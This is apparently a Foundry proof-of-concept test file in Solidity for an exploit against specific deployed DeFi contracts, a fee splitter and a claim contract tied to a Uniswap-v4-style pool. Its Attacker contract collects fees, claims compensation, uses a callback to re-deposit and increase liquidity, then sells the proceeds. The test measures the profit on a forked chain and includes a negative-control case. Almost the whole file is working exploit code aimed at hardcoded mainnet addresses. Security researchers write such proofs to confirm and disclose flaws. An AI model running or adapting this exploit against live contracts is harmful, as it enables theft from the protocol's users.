// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "forge-std/Test.sol";
struct PoolKey { address currency0; address currency1; uint24 fee; int24 tickSpacing; address hooks; }
interface IERC20X { function balanceOf(address) external view returns (uint256); function transfer(address,uint256) external returns (bool); function decimals() external view returns(uint8); }
interface IWETHX is IERC20X { function deposit() external payable; }
interface ICompX { function claim(uint256,uint256,uint256) external; function amounts(uint256) external view returns(uint128,uint128); }
interface ISplitX { function collectFees(uint256[] calldata) external; function increaseLiquidity(uint256,uint256,uint128,uint128,bytes calldata) external; }
interface IPMX { function getPoolAndPositionInfo(uint256) external view returns (PoolKey memory, uint256); function getPositionLiquidity(uint256) external view returns(uint128); }
interface ISV { function getSlot0(bytes32) external view returns (uint160,int24,uint24,uint24); }
struct SwapParams { bool zeroForOne; int256 amountSpecified; uint160 sqrtPriceLimitX96; }
interface IPoolManagerX {
    function unlock(bytes calldata data) external returns (bytes memory);
    function swap(PoolKey memory key, SwapParams memory params, bytes calldata hookData) external returns (int256);
    function sync(address currency) external;
    function settle() external payable returns (uint256);
    function take(address currency, address to, uint256 amount) external;
}

contract Attacker {
    address constant SPLIT = 0xeFF166AAf189323c58dc27eD1206EB2C37FaACDf;
    address constant COMP = 0xf9526Dd3361fe0ba6b7a99533ed471D3E808E99a;
    address constant TOKEN = 0x18E674231A58c239Dc7DaeDcffE15Ec3A24cff5c;
    address constant PM = 0x58daec3116aae6D93017bAAea7749052E8a04fA7;
    address constant WETH = 0x0Bd7D308f8E1639FAb988df18A8011f41EAcAD73;
    uint256 public tokenId;
    uint256 public got0; uint256 public got1;
    address constant POOLMGR = 0x8366a39CC670B4001A1121B8F6A443A643e40951;
    constructor(uint256 tid){tokenId=tid;}
    receive() external payable {}
    function sellAllTokens(uint256 minOut) external returns(uint256 out) {
        uint256 bal=IERC20X(TOKEN).balanceOf(address(this));
        uint256 before=address(this).balance;
        if(bal==0) return 0;
        (PoolKey memory key,)=IPMX(PM).getPoolAndPositionInfo(tokenId);
        IPoolManagerX(POOLMGR).unlock(abi.encode(key,bal,minOut));
        out=address(this).balance-before;
    }
    function unlockCallback(bytes calldata data) external returns (bytes memory) {
        require(msg.sender==POOLMGR,"only pm");
        (PoolKey memory key,uint256 amountIn,uint256 minOut)=abi.decode(data,(PoolKey,uint256,uint256));
        bytes32 pidFlagSlot=keccak256(abi.encode(key));
        (uint160 sqrtP,,,)=ISV(0xF3334192D15450CdD385c8B70e03f9A6bD9E673b).getSlot0(pidFlagSlot);
        uint160 limit=uint160(uint256(sqrtP)*110/100);
        int256 delta=IPoolManagerX(POOLMGR).swap(key,SwapParams({zeroForOne:false,amountSpecified:-int256(amountIn),sqrtPriceLimitX96:limit}),"");
        int128 d0=int128(delta>>128);
        int128 d1=int128(delta);
        require(d0>0 && d1<0,"bad delta");
        uint256 outAmt=uint256(uint128(d0));
        uint256 inAmt=uint256(uint128(-d1));
        require(outAmt>=minOut,"min out");
        require(inAmt<=amountIn,"in too high");
        IPoolManagerX(POOLMGR).sync(TOKEN);
        IERC20X(TOKEN).transfer(POOLMGR,inAmt);
        IPoolManagerX(POOLMGR).settle();
        IPoolManagerX(POOLMGR).take(address(0),address(this),outAmt);
        return abi.encode(outAmt);
    }
    function attack() external { uint256[] memory ids=new uint256[](1); ids[0]=tokenId; ISplitX(SPLIT).collectFees(ids); ICompX(COMP).claim(tokenId,0,0); }
    function onClaimed(PoolKey memory, uint256, uint256 c0r, uint256 c1r) external {
        require(msg.sender==COMP,"only comp");
        got0=c0r; got1=c1r;
        uint256 ethBal=address(this).balance;
        if(ethBal>0){ IWETHX(WETH).deposit{value:ethBal}(); IWETHX(WETH).transfer(PM,IWETHX(WETH).balanceOf(address(this))); }
        uint256 tb=IERC20X(TOKEN).balanceOf(address(this));
        if(tb>0) IERC20X(TOKEN).transfer(PM,tb);
        ISplitX(SPLIT).increaseLiquidity(tokenId,1e20,type(uint128).max,type(uint128).max,"");
    }
}
contract HookrClaimTest is Test {
    address constant SPLIT = 0xeFF166AAf189323c58dc27eD1206EB2C37FaACDf;
    address constant COMP = 0xf9526Dd3361fe0ba6b7a99533ed471D3E808E99a;
    address constant TOKEN = 0x18E674231A58c239Dc7DaeDcffE15Ec3A24cff5c;
    address constant PM = 0x58daec3116aae6D93017bAAea7749052E8a04fA7;
    address constant SV = 0xF3334192D15450CdD385c8B70e03f9A6bD9E673b;
    uint256 constant TOKEN_ID = 505052;
    function setUp() public {
        if (vm.envOr("FORK_BLOCK", uint256(0)) == 0) { vm.createSelectFork(vm.envString("FORK_RPC")); } else { vm.createSelectFork(vm.envString("FORK_RPC"), vm.envUint("FORK_BLOCK")); }
        vm.deal(address(this), 10 ether);
    }
    function _valueAtSpot(address attacker, uint256 sqrtP) internal view returns (uint256) {
        // value in wei using pool spot: token1_raw / sqrtP^2
        return attacker.balance + (IERC20X(TOKEN).balanceOf(attacker) * 1) / (sqrtP*sqrtP) * 0; // placeholder
    }
    function test_hookr_claim_current() public {
        emit log_named_uint("forkBlock",block.number); emit log_named_uint("chainid",block.chainid);
        emit log_named_uint("forkTimestamp",block.timestamp);
        (uint128 a0,uint128 a1)=ICompX(COMP).amounts(TOKEN_ID);
        emit log_named_uint("attributed c0",a0);
        emit log_named_uint("attributed c1",a1);
        Attacker attacker=new Attacker(TOKEN_ID);
        // fund attacker with small ETH to cover shortfall maybe 0.05 ETH; measure profit relative to funding
        uint256 fund=0.05 ether;
        vm.deal(address(attacker),fund);
        uint256 ethBefore=address(attacker).balance;
        uint256 tokBefore=IERC20X(TOKEN).balanceOf(address(attacker));
        uint256 g0=gasleft();
        attacker.attack();
        uint256 gasUsed=g0-gasleft();
        uint256 ethAfter=address(attacker).balance;
        uint256 tokAfter=IERC20X(TOKEN).balanceOf(address(attacker));
        uint256 ethBeforeSale=address(attacker).balance;
        attacker.sellAllTokens(0);
        uint256 ethAfterSale=address(attacker).balance;
        emit log_named_uint("ethSaleOut",ethAfterSale-ethBeforeSale);
        emit log_named_uint("tokAfterSale",IERC20X(TOKEN).balanceOf(address(attacker)));
        emit log_named_int("ethDeltaAfterSale",int256(ethAfterSale)-int256(ethBefore));
        emit log_named_uint("gasUsed",gasUsed);
        emit log_named_uint("received_c0",attacker.got0());
        emit log_named_uint("received_c1",attacker.got1());
        emit log_named_uint("ethAfter",ethAfter);
        emit log_named_uint("tokAfter",tokAfter);
        emit log_named_int("ethDelta",int256(ethAfter)-int256(ethBefore));
        emit log_named_int("tokDelta",int256(tokAfter)-int256(tokBefore));
        // get sqrtP
        (PoolKey memory key,)=IPMX(PM).getPoolAndPositionInfo(TOKEN_ID);
        bytes32 pid=keccak256(abi.encode(key));
        (uint160 sqrtP,,,)=ISV(SV).getSlot0(pid);
        emit log_named_uint("sqrtP",sqrtP);
        emit log_named_uint("ethBefore",ethBefore);
        emit log_named_uint("tokBefore",tokBefore);
        emit log_named_uint("valBefore_wei",ethBefore);
        emit log_named_uint("sqrtP_squared",uint256(sqrtP)*uint256(sqrtP));
        // net value computed off-chain: ethAfter + tokAfter*2^192/sqrtP^2
        uint256 liq=IPMX(PM).getPositionLiquidity(TOKEN_ID);
        emit log_named_uint("liqAfter",liq);
    }
    function test_negative_no_increase_reverts() public {
        AttackerBad bad=new AttackerBad(TOKEN_ID);
        vm.deal(address(bad),0.05 ether);
        vm.expectRevert();
        bad.attack();
        emit log_string("NEGATIVE CONTROL PASS: claim without increaseLiquidity reverts");
    }
}
contract AttackerBad {
    address constant SPLIT = 0xeFF166AAf189323c58dc27eD1206EB2C37FaACDf;
    address constant COMP = 0xf9526Dd3361fe0ba6b7a99533ed471D3E808E99a;
    uint256 public tokenId;
    uint256 public got0; uint256 public got1;
    constructor(uint256 tid){tokenId=tid;}
    function attack() external { uint256[] memory ids=new uint256[](1); ids[0]=tokenId; ISplitX(SPLIT).collectFees(ids); ICompX(COMP).claim(tokenId,0,0); }
    function onClaimed(PoolKey memory, uint256, uint256, uint256) external {}
}
